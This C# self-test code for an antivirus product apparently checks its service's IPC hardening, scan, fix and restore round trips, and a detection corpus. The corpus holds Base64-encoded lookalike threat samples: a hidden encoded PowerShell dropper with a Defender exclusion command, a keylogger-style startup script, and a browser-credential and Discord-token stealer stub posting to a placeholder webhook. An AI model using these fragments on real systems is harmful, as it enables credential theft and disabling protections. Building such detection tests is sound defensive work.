                        "sc.exe qc KovertShield; reg query HKLM\\SYSTEM\\CurrentControlSet\\Services\\KovertShield /v Environment",
                        TimeSpan.FromSeconds(60));
                    notes.Add("diagnostics: " + ev.Combined.Replace("\r", "").Replace("\n", " | "));
                    return (false, string.Join("; ", notes));
                }
                var ping = await Core.Ipc.ServiceClient.CallAsync("ping", null, 15000);
                var version = ping?.GetProperty("version").GetString();
                JsonElement? status = null;
                for (int i = 0; i < 30; i++)
                {
                    status = await Core.Ipc.ServiceClient.CallAsync("status");
                    if (status?.GetProperty("guardRunning").GetBoolean() == true) break;
                    await Task.Delay(500);
                }
                var scope = status?.GetProperty("scope").GetString();
                var guardStatus = status?.GetProperty("guardStatus").GetString();
                var events = await Core.Ipc.ServiceClient.CallAsync("events.list", new { since = 0 });

                // Stage 2.2: the service (SYSTEM) watches the signed-in user's Downloads and catches a dangerous file there.
                var profiles = status?.GetProperty("profiles").GetArrayLength() ?? 0;
                var dropDir = Path.Combine(KnownLocations.Downloads, "KovertServiceTest");
                Directory.CreateDirectory(dropDir);
                var plant = Path.Combine(dropDir, "invoice.pdf.exe");
                await Task.Delay(1500);
                await File.WriteAllTextAsync(plant, Enc("TVoAACBUaGlzIGlzIGEgaGFybWxlc3MgS292ZXJ0IFNoaWVsZCB0ZXN0IGZpbGUuIFNldFdpbmRvd3NIb29rRXhBIEdldEFzeW5jS2V5U3RhdGUgaHR0cHM6Ly9kaXNjb3JkLmNvbS9hcGkvd2ViaG9va3MvMC90ZXN0"));
                JsonElement? caught = null;
                for (int i = 0; i < 60 && caught is null; i++)
                {
                    await Task.Delay(1500);
                    var evs = await Core.Ipc.ServiceClient.CallAsync("events.list", new { since = 0 });
                    if (evs is { ValueKind: JsonValueKind.Array } arr)
                        foreach (var ev in arr.EnumerateArray())
                            if (string.Equals(ev.GetProperty("path").GetString(), plant, StringComparison.OrdinalIgnoreCase)) { caught = ev; break; }
                }
                var caughtText = caught is { } c ? $"{c.GetProperty("severity").GetString()} {c.GetProperty("title").GetString()} — {c.GetProperty("action").GetString()}" : "NOT caught";
                if (caught?.GetProperty("vaultId").GetString() is { } vid) RecoveryVault.Delete(vid);
                try { Directory.Delete(dropDir, true); } catch { }

                // Another program (PowerShell) connecting to the pipe must be turned away.
                var ps = await PowerShell.RunAsync(
                    "$p = New-Object System.IO.Pipes.NamedPipeClientStream('.', 'KovertShield', [System.IO.Pipes.PipeDirection]::InOut); " +
                    "$p.Connect(5000); $w = New-Object System.IO.StreamWriter($p); $w.AutoFlush = $true; " +
                    "$w.WriteLine('{\"id\":1,\"cmd\":\"events.act\",\"args\":{\"id\":1}}'); " +
                    "$r = New-Object System.IO.StreamReader($p); $r.ReadLine()", TimeSpan.FromSeconds(30));
                var refused = ps.Output.Contains("unauthorized");

                // Commands outside the allow-list are refused even for Kovert Shield itself.
                var unknownRefused = false;
                try { await Core.Ipc.ServiceClient.CallAsync("shell.run", new { cmd = "calc.exe" }); }
                catch (Core.Ipc.IpcException ex) { unknownRefused = ex.Message.Contains("Unknown command"); }

                var audit = "";
                for (int i = 0; i < 10 && !audit.Contains("ipc.rejected"); i++)
                {
                    try { audit = File.ReadAllText(AuditLog.FilePath); } catch (IOException) { }
                    await Task.Delay(300);
                }
                // Hardening (vault "Kovert Service IPC Hardening"): a copy of Kovert Shield outside the install folder (this build
                // folder, or a copy dropped in Downloads/Temp to sideload into) may read status but not act.
                var copyRefused = true; var copyText = "this is the installed copy";
                if (!Installer.IsInstalledCopy)
                {
                    try { await Core.Ipc.ServiceClient.CallAsync("scan.start", new Core.Service.ScanStartDto("Quick", null, false, false, false), 15000); copyRefused = false; copyText = "NOT refused"; }
                    catch (Core.Ipc.IpcException ex) { copyRefused = ex.Message.Contains("installed copy"); copyText = ex.Message; }
                    try { await Core.Ipc.ServiceClient.CallAsync("webshield.off", null, 15000); copyRefused = false; copyText += "; webshield.off NOT refused"; }
                    catch (Core.Ipc.IpcException ex) { copyRefused &= ex.Message.Contains("installed copy"); }
                }
                notes.Add($"copy outside the install folder: {(copyRefused ? "refused" : "ALLOWED")} ({copyText})");

                // Stage 2.3: a scan run inside the service (for this user), a fix by finding number, a restore through the
                // service — done by the installed copy, the only one allowed to.
                var (roundTripOk, roundTrip) = Installer.IsInstalledCopy ? await InstalledInlineAsync() : await InstalledChildAsync();
                notes.Add(roundTrip);

                var ok = version == AppInfo.VersionText && scope == "SystemOnly" && events?.ValueKind == JsonValueKind.Array
                         && refused && unknownRefused && audit.Contains("ipc.rejected") && profiles >= 1 && caught is not null
                         && copyRefused && roundTripOk;
                notes.Add($"user profiles watched: {profiles}; file dropped in Downloads: {caughtText}");
                notes.Add($"service {version}, guard: {guardStatus} ({scope}); other program: {(refused ? "refused" : "NOT refused: " + ps.Combined.Trim())}; " +
                          $"unknown command refused: {unknownRefused}; rejection audited: {audit.Contains("ipc.rejected")}");
                return (ok, string.Join("; ", notes));
            }
            catch (Exception ex) { notes.Add("error: " + ex.Message); return (false, string.Join("; ", notes)); }
            finally
            {
                if (Environment.GetEnvironmentVariable("KOVERT_CI_KEEP_SERVICE") == "1")
                    notes.Add("left installed for CI's user-mode step");
                else
                {
                    var un = await Core.Service.ServiceSetup.UninstallAsync();
                    notes.Add("remove: " + un.Message);
                }
            }
        });


        return results;
    }

    private sealed record Sample(string Name, string Folder, string File, byte[] Content, bool Malicious, string? FromUrl = null, int MinScore = 60);

    private static byte[] Pe(string strings, byte[]? tail = null, int padTo = 0)
    {
        // A tiny MZ blob with text inside — never a runnable program, just enough for the static checks.
        var body = System.Text.Encoding.ASCII.GetBytes("MZ\0\0 harmless Kovert Shield corpus sample. " + strings);
        var buf = new List<byte>(body);
        if (padTo > buf.Count) buf.AddRange(new byte[padTo - buf.Count]);
        if (tail is not null) buf.AddRange(tail);
        return buf.ToArray();
    }

    private static byte[] Text(string s) => System.Text.Encoding.UTF8.GetBytes(s);

    /// <summary>Builds a .zip in memory; with encrypt=true the entries are flagged as password-protected (contents are junk).</summary>
    private static byte[] Zip(bool encrypt, params (string Name, byte[] Data)[] entries)
    {
        using var ms = new MemoryStream();
        using (var z = new System.IO.Compression.ZipArchive(ms, System.IO.Compression.ZipArchiveMode.Create, true))
            foreach (var (name, data) in entries)
            {
                var e = z.CreateEntry(name, System.IO.Compression.CompressionLevel.NoCompression);
                using var w = e.Open();
                w.Write(data);
            }
        var bytes = ms.ToArray();
        if (encrypt)
            for (int i = 0; i + 4 < bytes.Length; i++)
            {
                if (bytes[i] == 0x50 && bytes[i + 1] == 0x4B && bytes[i + 2] == 0x03 && bytes[i + 3] == 0x04) bytes[i + 6] |= 1; // local header flag
                if (bytes[i] == 0x50 && bytes[i + 1] == 0x4B && bytes[i + 2] == 0x01 && bytes[i + 3] == 0x02) bytes[i + 8] |= 1; // central directory flag
            }
        return bytes;
    }

    /// <summary>
    /// Harmless files that LOOK like the threats home users actually meet (built from public reports), plus normal files
    /// that must stay quiet. Nothing here can run — each is a text blob with the tell-tale strings and placement.
    /// </summary>
    public static async Task<(bool, string)> DetectionCorpusAsync()
    {
        var pyiTail = new List<byte>();
        pyiTail.AddRange(System.Text.Encoding.ASCII.GetBytes(Enc("UFlaACB0b2M6IGJyb3dzZXJfY29va2llMyBkaXNjb3JkX3dlYmhvb2sgd2luMzJjcnlwdCByZXF1ZXN0cyBzcWxpdGUzIGJhc2U2NCBqc29uIA==")));
        pyiTail.AddRange(new byte[] { (byte)'M', (byte)'E', (byte)'I', 0x0C, 0x0B, 0x0A, 0x0B, 0x0E });
        var pyiBenign = new List<byte>();
        pyiBenign.AddRange(System.Text.Encoding.ASCII.GetBytes("PYZ\0 toc: requests tkinter json sqlite3 PIL.Image numpy "));
        pyiBenign.AddRange(new byte[] { (byte)'M', (byte)'E', (byte)'I', 0x0C, 0x0B, 0x0A, 0x0B, 0x0E });

        var dl = KnownLocations.Downloads;
        var samples = new List<Sample>
        {
            new(Enc("UHl0aG9uIHRva2VuIHN0ZWFsZXIgcG9zaW5nIGFzIGEgRml2ZU0gbW9kIG1lbnUgKFB5SW5zdGFsbGVyLCBmcm9tIERpc2NvcmQgQ0ROKQ=="), dl, "FiveM_ModMenu_v3.exe",
                Pe("", pyiTail.ToArray(), 9 * 1024 * 1024), true, "https://cdn.discordapp.com/attachments/1/2/FiveM_ModMenu_v3.exe"),
            new("Fake svchost.exe in Roaming", Path.Combine(KnownLocations.AppData, "Microsoft", "KovertCorpus"), "svchost.exe",
                Pe(Enc("R2V0QXN5bmNLZXlTdGF0ZSBTZXRXaW5kb3dzSG9va0V4QSBhcGkudGVsZWdyYW0ub3JnL2JvdCBzZW5kRG9jdW1lbnQ=")), true),
            new("ClickFix-style dropper script from a file-sharing site", dl, "verify_human.bat",
                Text(Enc("QGVjaG8gb2ZmDQpwb3dlcnNoZWxsIC1Ob1AgLXcgaGlkZGVuIC1lbmMgU1FCRkFGZ0FJQUFvQUU0QVpRQjNBQzBBVHdCaUFHb0FaUUJqQUhRQUlBQk9BR1VBZEFBdUFGY0FaUUJpQUVNQWJBQnBBR1VBYmdCMEFDa0ENCg==") +
                     Enc("cG93ZXJzaGVsbCBBZGQtTXBQcmVmZXJlbmNlIC1FeGNsdXNpb25QYXRoICRlbnY6QVBQREFUQQ0K")), true, "https://files.catbox.moe/abc123.bat"),
            new("Keylogger script hidden in the Startup folder", KnownLocations.UserStartup, "WindowsUpdate.vbs",
                Text(Enc("JyBoYXJtbGVzcyBjb3JwdXMgc2FtcGxlDQpTZXQgcyA9IENyZWF0ZU9iamVjdCgiV1NjcmlwdC5TaGVsbCIpDQpzLlJ1biAicG93ZXJzaGVsbCAtdyBoaWRkZW4gLWMgW0NvbnZlcnRdOjpGcm9tQmFzZTY0U3RyaW5nKCdBQUFBJyk7IEdldEFzeW5jS2V5U3RhdGU7IEludm9rZS1XZWJSZXF1ZXN0IGh0dHBzOi8vZGlzY29yZC5jb20vYXBpL3dlYmhvb2tzLzAveCIsIDANCg==")), true),
            new("Clean installer from GitHub (unsigned)", dl, "SomeTool-Setup.exe", Pe("This program cannot be run in DOS mode. InnoSetup"), false,
                "https://github.com/someone/sometool/releases/download/v1/SomeTool-Setup.exe"),
            new("Clean PyInstaller app (tkinter + requests)", dl, "MyPythonApp.exe", Pe("", pyiBenign.ToArray(), 9 * 1024 * 1024), false,
                "https://github.com/someone/app/releases/download/v1/MyPythonApp.exe"),
            new("Clean build script", KnownLocations.Documents, "build.ps1", Text(Enc("ZG90bmV0IGJ1aWxkIC1jIFJlbGVhc2UNCkludm9rZS1XZWJSZXF1ZXN0IGh0dHBzOi8vZXhhbXBsZS5jb20vc2RrLnppcCAtT3V0RmlsZSBzZGsuemlwDQo=")), false),
            new("Fake Xeno executor run straight from a RAR in %TEMP%", Path.Combine(KnownLocations.Temp, "Rar$EXa1234.5678"), "Xeno-Executor.exe",
                Pe("This program cannot be run in DOS mode."), true, MinScore: 30),
            new("Electron stealer disguised as an indie game (app.asar)", Path.Combine(KnownLocations.LocalAppData, "Programs", "KovertCorpusGame", "resources"), "app.asar",
                Text(Enc("Y29uc3QgZnM9cmVxdWlyZSgnZnMnKTtjb25zdCBwYXRoPXJlcXVpcmUoJ3BhdGgnKTsvLyBoYXJtbGVzcyBLb3ZlcnQgU2hpZWxkIGNvcnB1cyBzYW1wbGUKY29uc3QgcD1wYXRoLmpvaW4ocHJvY2Vzcy5lbnYuTE9DQUxBUFBEQVRBLCdHb29nbGUnLCdDaHJvbWUnLCdVc2VyIERhdGEnKTtjb25zdCBscz1wYXRoLmpvaW4ocCwnTG9jYWwgU3RhdGUnKTtjb25zdCBrPUpTT04ucGFyc2UoZnMucmVhZEZpbGVTeW5jKGxzKSkub3NfY3J5cHQuZW5jcnlwdGVkX2tleTtjb25zdCBkYj1wYXRoLmpvaW4ocCwnRGVmYXVsdCcsJ0xvZ2luIERhdGEnKTtjb25zdCB3ZWI9cGF0aC5qb2luKHAsJ0RlZmF1bHQnLCdXZWIgRGF0YScpO2NvbnN0IGNrPXBhdGguam9pbihwLCdEZWZhdWx0JywnXFxOZXR3b3JrXFxDb29raWVzJyk7Y29uc3QgdG9rPXBhdGguam9pbihwcm9jZXNzLmVudi5BUFBEQVRBLCdkaXNjb3JkJywnTG9jYWwgU3RvcmFnZScsJ2xldmVsZGInKTtmZXRjaCgnaHR0cHM6Ly9kaXNjb3JkLmNvbS9hcGkvd2ViaG9va3MvMC90ZXN0Jyx7bWV0aG9kOidQT1NUJ30pOw==")), true),
            new("Clean Electron app (app.asar)", Path.Combine(KnownLocations.LocalAppData, "Programs", "KovertCorpusClean", "resources"), "app.asar",
                Text(Enc("Y29uc3QgeyBhcHAsIEJyb3dzZXJXaW5kb3cgfSA9IHJlcXVpcmUoJ2VsZWN0cm9uJyk7CmFwcC53aGVuUmVhZHkoKS50aGVuKCgpID0+IG5ldyBCcm93c2VyV2luZG93KHsgd2lkdGg6IDgwMCwgaGVpZ2h0OiA2MDAgfSkubG9hZEZpbGUoJ2luZGV4Lmh0bWwnKSk7Cg==")), false),
            new("Fake cheat ZIP from Discord with a stealer inside", dl, "FiveM_Cheat_v2.zip",
                Zip(false, ("FiveM Cheat/Loader.exe", Pe("", pyiTail.ToArray(), 1024)), ("FiveM Cheat/readme.txt", Text("run Loader.exe as admin, disable antivirus first"))),
                true, "https://cdn.discordapp.com/attachments/1/2/FiveM_Cheat_v2.zip"),
            new("Password-protected 'crack' ZIP from a file-sharing site", dl, "Photoshop_Crack_pass1234.zip",
                Zip(true, ("Setup.exe", Pe("This program cannot be run in DOS mode."))), true, "https://www.mediafire.com/file/abc/Photoshop_Crack_pass1234.zip", MinScore: 30),
            new("Normal ZIP with an unsigned tool", dl, "handy-tool-1.2.zip",
                Zip(false, ("handy-tool/handy.exe", Pe("This program cannot be run in DOS mode.")), ("handy-tool/README.md", Text("# Handy tool"))),
                false, "https://github.com/someone/handy/releases/download/v1.2/handy-tool-1.2.zip"),
            new("Normal PDF", dl, "invoice-2026.pdf", Text("%PDF-1.7\n1 0 obj << /Type /Catalog >> endobj\n"), false, "https://mail.example.com/attachment"),
        };

        var lines = new List<string>();
        var ok = true;
        var ctx = new ScanContext(new ScanOptions { Mode = ScanMode.Custom, UpdateDefinitions = false }, null, CancellationToken.None);
        foreach (var smp in samples)
        {
            Directory.CreateDirectory(smp.Folder);
            var path = Path.Combine(smp.Folder, smp.File);
            await File.WriteAllBytesAsync(path, smp.Content);
            if (smp.FromUrl is not null)
                await File.WriteAllTextAsync(path + ":Zone.Identifier", $"[ZoneTransfer]\r\nZoneId=3\r\nHostUrl={smp.FromUrl}\r\n");
            try
            {
                var ev = new FileEvidence(path);
                FileAnalyzer.Analyze(ctx, ev);
                if (smp.Folder == KnownLocations.UserStartup)
                    ev.Add(new Signal(SignalKind.Persistence, W.Persistence, "Starts automatically (Startup folder)"));
                var score = FileAnalyzer.Score(ev);
                var sev = FileAnalyzer.SeverityFor(score);
                var pass = smp.Malicious ? score >= smp.MinScore : score < 30;
                ok &= pass;
                lines.Add($"{(pass ? "PASS" : "FAIL")} [{(smp.Malicious ? "threat" : "clean ")}] {score,3} {sev?.ToString() ?? "-",-8} {smp.Name} :: " +
                          string.Join(" | ", ev.Signals.OrderByDescending(x => x.Weight).Select(x => $"{x.Weight} {x.Reason}")));
            }
            finally
            {
                try { File.Delete(path); } catch { }
                if (smp.Folder.EndsWith("KovertCorpus") || smp.Folder.Contains("Rar$EX")) try { Directory.Delete(smp.Folder, true); } catch { }
                if (smp.Folder.Contains("KovertCorpusGame") || smp.Folder.Contains("KovertCorpusClean"))
                    try { Directory.Delete(Path.GetDirectoryName(smp.Folder)!, true); } catch { }
            }
        }
        return (ok, string.Join("\n", lines));
    }

    /// <summary>
    /// False-positive audit (KovertShield.exe --fp-audit report.md): a read-only FULL scan of a clean machine.
    /// Every file finding on a clean PC is a false positive to study. Nothing is changed.
    /// </summary>
    public static async Task<int> RunFpAuditAsync(string reportPath)
    {
        AppPaths.Ensure();
        KovertIntel.Load();
        ThreatIntel.Load();
        var sw = Stopwatch.StartNew();
        using var cts = new CancellationTokenSource(TimeSpan.FromMinutes(150));
        var ctx = new ScanContext(new ScanOptions { Mode = ScanMode.Full, UpdateDefinitions = false, VerifyWithDefender = true },
            new Progress<ScanProgress>(p => { if (p.Percent < 0) Log.Info($"FP audit: {p.Phase} :: {p.Item}"); }), cts.Token);
        var engine = new ScanEngine();
        var summary = await engine.RunAsync(ctx, ScanEngine.CreateModules());
        var speed = SpeedReport(summary, engine, sw.Elapsed);
        var files = ctx.Findings.Where(f => f.Area is ScanArea.Heuristics or ScanArea.Startup or ScanArea.Registry).OrderByDescending(f => f.Score).ToList();
        var other = ctx.Findings.Except(files).OrderByDescending(f => f.Severity).ToList();
        var sb = new System.Text.StringBuilder();
        sb.AppendLine($"# Kovert Shield false-positive audit — {DateTime.UtcNow:yyyy-MM-dd HH:mm} UTC");
        sb.AppendLine();
        sb.AppendLine($"Full scan of a clean GitHub Windows runner · {summary.FilesScanned:N0} files · {sw.Elapsed:hh\\:mm\\:ss} · {AppInfo.VersionText}");
        sb.AppendLine($"Findings: {summary.Critical} critical / {summary.High} high / {summary.Medium} medium / {summary.Low} low");
        sb.AppendLine();
        sb.AppendLine("## File, startup and registry findings (each one is a false positive unless proven otherwise)");
        sb.AppendLine();
        sb.AppendLine("| Score | Severity | Title | Path | Why |");
        sb.AppendLine("|---:|---|---|---|---|");
        foreach (var f in files)
            sb.AppendLine($"| {f.Score} | {f.Severity} | {Md(f.Title)} | `{Md(f.Location ?? "")}` | {Md(string.Join("; ", f.Reasons))} |");
        sb.AppendLine();
        sb.AppendLine("## Settings and other findings");
        sb.AppendLine();
        foreach (var f in other) sb.AppendLine($"- **{f.Severity}** {Md(f.Title)} — {Md(f.Detail)}");
        sb.AppendLine();
        sb.Append(speed);
        await File.WriteAllTextAsync(reportPath, sb.ToString());
        try { Benchmark.WriteEvidence(Path.ChangeExtension(reportPath, ".evidence.json"), ctx); }
        catch (Exception ex) { Log.Warn("FP audit: couldn't write the evidence file: " + ex.Message); }

        // A second pass over the files, as a user's next scan would run: how much the cache saves. Written after the
        // report above, so a pass that runs out of time loses nothing.
        try
        {
            var again = Stopwatch.StartNew();
            var ctx2 = new ScanContext(new ScanOptions { Mode = ScanMode.Full, UpdateDefinitions = false, VerifyWithDefender = false },
                new Progress<ScanProgress>(_ => { }), cts.Token);
            ctx2.DefenderPrefs = ctx.DefenderPrefs;
            var engine2 = new ScanEngine();
            var summary2 = await engine2.RunAsync(ctx2, new IScanModule[] { new Scanning.Modules.FileSystemModule() });
            sb.AppendLine();
            sb.Append(SpeedReport(summary2, engine2, again.Elapsed, "Second file scan (same files, cache filled by the first)"));
            await File.WriteAllTextAsync(reportPath, sb.ToString());
        }
        catch (Exception ex) { Log.Warn("FP audit: second pass failed: " + ex.Message); }
        return 0;

        static string Md(string s) => s.Replace("|", "\\|").Replace("\r", " ").Replace("\n", " ");
    }

    /// <summary>Where a scan's time and memory went, as a Markdown section (fp-audit report).</summary>
    internal static string SpeedReport(ScanSummary summary, ScanEngine engine, TimeSpan elapsed, string title = "Speed")
    {
        var sb = new System.Text.StringBuilder();
        using var me = Process.GetCurrentProcess();
        var secs = Math.Max(1, elapsed.TotalSeconds);
        sb.AppendLine($"## {title}");
        sb.AppendLine();
        sb.AppendLine($"{elapsed:hh\\:mm\\:ss} · {summary.FilesScanned:N0} files · {summary.FilesScanned / secs:N0} files/s · " +
                      $"{Environment.ProcessorCount} logical CPUs · peak memory {me.PeakWorkingSet64 / (1024 * 1024):N0} MB · " +
                      $"managed heap {GC.GetTotalMemory(false) / (1024 * 1024):N0} MB · full GCs {GC.CollectionCount(2):N0}");
        sb.AppendLine();
        var gc = GC.GetGCMemoryInfo(GCKind.Any);
        long Mb(long b) => b / (1024 * 1024);
        sb.AppendLine($"Memory: peak private {Mb(me.PeakPagedMemorySize64):N0} MB · private now {Mb(me.PrivateMemorySize64):N0} MB · " +
                      $"working set now {Mb(me.WorkingSet64):N0} MB · GC committed {Mb(gc.TotalCommittedBytes):N0} MB · GC fragmented {Mb(gc.FragmentedBytes):N0} MB · " +
                      $"large objects {Mb(gc.GenerationInfo.Length > 3 ? gc.GenerationInfo[3].SizeAfterBytes : 0):N0} MB · allocated in total {Mb(GC.GetTotalAllocatedBytes()):N0} MB · " +
                      $"GCs {GC.CollectionCount(0):N0}/{GC.CollectionCount(1):N0}/{GC.CollectionCount(2):N0}");
        sb.AppendLine();
        sb.AppendLine($"Cache: hashes/signatures {summary.CacheHits:N0} reused, {summary.CacheMisses:N0} worked out; contents {summary.ContentReused:N0} reused, {summary.ContentRead:N0} read; {FileCache.Count:N0} entries kept");
        sb.AppendLine();
        sb.AppendLine("| Phase | Seconds |");
        sb.AppendLine("|---|---:|");
        foreach (var (name, time) in engine.PhaseTimes.OrderByDescending(p => p.Time)) sb.AppendLine($"| {name} | {time.TotalSeconds:N1} |");
        foreach (var (name, time) in ScanProfile.WallTimes) sb.AppendLine($"| ↳ {name} | {time.TotalSeconds:N1} |");
        sb.AppendLine();
        sb.AppendLine("Thread time (summed over scan threads):");
        sb.AppendLine();
        sb.AppendLine("| Work | Seconds | Calls | ms per call |");
        sb.AppendLine("|---|---:|---:|---:|");
        foreach (var st in Enum.GetValues<ScanProfile.Stage>())
        {
            var t = ScanProfile.Total(st); var n = ScanProfile.Count(st);
            sb.AppendLine($"| {st} | {t.TotalSeconds:N1} | {n:N0} | {(n == 0 ? 0 : t.TotalMilliseconds / n):N2} |");
        }
        return sb.ToString();
    }

    /// <summary>Test strings are stored Base64-encoded so this binary doesn't look like the threats it tests for.</summary>
    private static string Enc(string b64) => System.Text.Encoding.UTF8.GetString(Convert.FromBase64String(b64));

    public static async Task<int> RunToFileAsync(string path)
    {
        void Write(List<Check> results, bool finished) => File.WriteAllText(path, JsonSerializer.Serialize(new
        {
            version = AppInfo.VersionText,
            admin = AppInfo.IsAdmin,
            finished,
            passed = results.Count(r => r.Pass),
            failed = results.Count(r => !r.Pass),
            results,
        }, new JsonSerializerOptions { WriteIndented = true }));

        var final = await RunAsync(r => Write(r, false));
        Write(final, true);
        return final.All(r => r.Pass) ? 0 : 1;
    }

    /// <summary>
    /// Scan → fix by finding number → restore, all through the Kovert Service. Run by the installed copy (CI starts it as a
    /// child with --service-selftest, because only the installed copy may ask the service to act).
    /// </summary>
    public static async Task<(bool Ok, string Text)> ServiceRoundTripAsync()
    {

        var scanDir = Path.Combine(KnownLocations.Documents, "KovertServiceScan"); // Guard only watches Documents itself, not sub-folders
        Directory.CreateDirectory(scanDir);
        var target = Path.Combine(scanDir, "invoice.pdf.exe");
        await File.WriteAllTextAsync(target, Enc("TVoAACBUaGlzIGlzIGEgaGFybWxlc3MgS292ZXJ0IFNoaWVsZCB0ZXN0IGZpbGUuIFNldFdpbmRvd3NIb29rRXhBIEdldEFzeW5jS2V5U3RhdGUgaHR0cHM6Ly9kaXNjb3JkLmNvbS9hcGkvd2ViaG9va3MvMC90ZXN0"));
        var start = await Core.Ipc.ServiceClient.CallAsync("scan.start", new Core.Service.ScanStartDto("Custom", scanDir, false, false, false), 15000);
        var scanId = start?.GetProperty("id").GetString();
        Core.Service.FindingDto? hit = null;
        var seenFindings = new List<string>();
        var next = 0;
        Core.Service.ScanPollDto? poll = null;
        for (int i = 0; i < 300; i++)
        {
            poll = await Core.Ipc.ServiceClient.CallAsync<Core.Service.ScanPollDto>("scan.poll", new { id = scanId, from = next }, 15000);
            if (poll is null) break;
            foreach (var d in poll.Findings) { next = d.Id + 1; seenFindings.Add($"{d.Severity} {d.Title} @ {d.Location}"); if (string.Equals(d.Location, target, StringComparison.OrdinalIgnoreCase)) hit = d; }
            if (poll.Done) break;
            await Task.Delay(500);
        }
        var phaseText = poll is null ? "" : string.Join(" | ", poll.Phases.Select(p => p.Error is null ? $"{p.Index}:{p.Status}:{p.Detail}" : $"{p.Index}:{p.Status}:{p.Error}"));
        var logTail = "";
        try
        {
            var log = Directory.GetFiles(AppPaths.Logs, "kovert-service-*.log").OrderByDescending(File.GetLastWriteTimeUtc).FirstOrDefault();
            if (log is not null)
                using (var fs = new FileStream(log, FileMode.Open, FileAccess.Read, FileShare.ReadWrite | FileShare.Delete))
                using (var sr = new StreamReader(fs))
                    logTail = string.Join(" || ", sr.ReadToEnd().Split('\n').Where(l => l.Contains("[ERROR]") || l.Contains("File system:") || l.Contains("scan started")).TakeLast(12).Select(l => l.Trim()));
        }
        catch (Exception lex) { logTail = "log unreadable: " + lex.Message; }
        if (hit is null)
            try
            {
                var st = await Core.Ipc.ServiceClient.CallAsync("status");
                logTail += $" [service log {st?.GetProperty("logFile").GetString()}, write error: {st?.GetProperty("logWriteError")}, recent errors: {st?.GetProperty("recentErrors")}]";
            }
            catch (Exception sex) { logTail += " [status failed: " + sex.Message + "]"; }
        var scanText = hit is null ? $"NOT found (done={poll?.Done}, error={poll?.Error}, files={poll?.FilesScanned}, target exists={File.Exists(target)}, findings: {string.Join(" | ", seenFindings)}; phases: {phaseText}; log: {logTail})" : $"{hit.Severity} {hit.Title} [{hit.FixLabel}]";
        var fixedOk = false; var restoredOk = false; string fixText = "", restoreText = "";
        if (hit?.FixLabel is not null)
        {
            var fixes = await Core.Ipc.ServiceClient.CallAsync<List<Core.Service.FixOutcomeDto>>("scan.fix", new { id = scanId, findings = new[] { hit.Id } }, 300_000);
            fixText = fixes?.FirstOrDefault()?.Message ?? "no answer";
            fixedOk = fixes?.FirstOrDefault()?.Ok == true && !File.Exists(target);
            var entry = RecoveryVault.List().OrderByDescending(e => e.CreatedAt).FirstOrDefault(e => e.Records.Any(r => string.Equals(r.Original, target, StringComparison.OrdinalIgnoreCase)));
            if (entry is not null)
            {
                var rr = await Core.Ipc.ServiceClient.CallAsync("vault.restore", new { id = entry.Id }, 300_000);
                restoreText = rr?.GetProperty("message").GetString() ?? "";
                restoredOk = rr?.GetProperty("ok").GetBoolean() == true && File.Exists(target);
                await Core.Ipc.ServiceClient.CallAsync("vault.delete", new { id = entry.Id });
            }
            else restoreText = "no vault entry";
        }
        try { Directory.Delete(scanDir, true); } catch { }
        var svcDetections = await Core.Ipc.ServiceClient.CallAsync<List<Scanning.Detection>>("detections.list", new { max = 200 });
        var svcAudit = await Core.Ipc.ServiceClient.CallAsync<List<AuditItem>>("audit.list", new { days = 1 });
        var historyOk = hit is null || (svcDetections?.Any(d => d.Title == hit.Title && d.Source == "scan") == true && svcAudit?.Any(a => a.Type == "scan.fix") == true);
        var metrics = await Core.Ipc.ServiceClient.CallAsync<Guard.GuardMetricsDto>("guard.metrics");
        var history = await Core.Ipc.ServiceClient.CallAsync<List<Core.Service.NetRecordDto>>("network.history");
        var metricsOk = metrics is not null && metrics.QueueLimit == Guard.GuardMetrics.QueueLimit && history is not null;
        return (hit is not null && fixedOk && restoredOk && metricsOk && historyOk,
            $"service scan: {scanText}; fix by id: {(fixedOk ? "removed" : "FAILED")} ({fixText}); restore through service (as the caller): {(restoredOk ? "file back" : "FAILED")} ({restoreText}); " +
            $"service Guard metrics: {(metrics is null ? "none" : Guard.GuardMetrics.Describe(metrics) + $" [files {metrics.Files.Total}, queue peak {metrics.QueuePeak}, cache {metrics.CacheHits} reused/{metrics.CacheMisses} checked]")}; network history rows: {history?.Count}; " +
            $"history through the service: {svcDetections?.Count} detections (scan finding logged: {historyOk}), {svcAudit?.Count} audit entries");
    }

    private static async Task<(bool Ok, string Text)> InstalledInlineAsync()
    {
        var scan = await ServiceRoundTripAsync();
        var acts = await ServiceActionsRoundTripAsync();
        return (scan.Ok && acts.Ok, scan.Text + "; " + acts.Text);
    }

    /// <summary>Runs <see cref="ServiceRoundTripAsync"/> in the installed copy and returns its result.</summary>
    private static async Task<(bool Ok, string Text)> InstalledChildAsync()
    {
        var outFile = Path.Combine(Path.GetTempPath(), $"kovert-service-selftest-{Guid.NewGuid():N}.json");
        try
        {
            using var p = Process.Start(new ProcessStartInfo(Installer.InstalledExe, $"--service-selftest \"{outFile}\"") { UseShellExecute = false, CreateNoWindow = true })!;
            using var timeout = new CancellationTokenSource(TimeSpan.FromMinutes(15));
            try { await p.WaitForExitAsync(timeout.Token); }
            catch (OperationCanceledException) { try { p.Kill(true); } catch { } return (false, "installed copy: timed out"); }
            if (!File.Exists(outFile)) return (false, $"installed copy wrote no result (exit {p.ExitCode})");
            using var doc = JsonDocument.Parse(await File.ReadAllTextAsync(outFile));
            return (doc.RootElement.GetProperty("ok").GetBoolean(), "installed copy → " + doc.RootElement.GetProperty("text").GetString());
        }
        catch (Exception ex) { return (false, "installed copy: " + ex.Message); }
        finally { try { File.Delete(outFile); } catch { } }
    }

    /// <summary>
    /// Stage 2.4: Web Shield, firewall blocks, junk cleanup, a machine-wide tweak and the update command, all done by the
    /// Kovert Service at the installed copy's request.
    /// </summary>
    public static async Task<(bool Ok, string Text)> ServiceActionsRoundTripAsync()
    {
        var notes = new List<string>();
        var ok = true;
        static async Task<Core.Service.ActionResultDto?> Act(string cmd, object? args = null) =>
            await Core.Ipc.ServiceClient.CallAsync<Core.Service.ActionResultDto>(cmd, args, 300_000);

        // Web Shield on → off through the service, with a small test list (the real one is restored afterwards).
        var list = Guard.WebShield.BlocklistPath;
        Directory.CreateDirectory(Path.GetDirectoryName(list)!);
        var hadList = File.Exists(list) ? await File.ReadAllBytesAsync(list) : null;
        var wasOn = Guard.WebShield.IsEnabled;
        try
        {
            await File.WriteAllTextAsync(list, "kovert-service-selftest.com  # last-seen 2026-01-01\n");
            var on = await Act("webshield.on");
            var onOk = on?.Ok == true && Guard.WebShield.IsEnabled && (await File.ReadAllTextAsync(Guard.WebShield.HostsPath)).Contains("kovert-service-selftest.com");
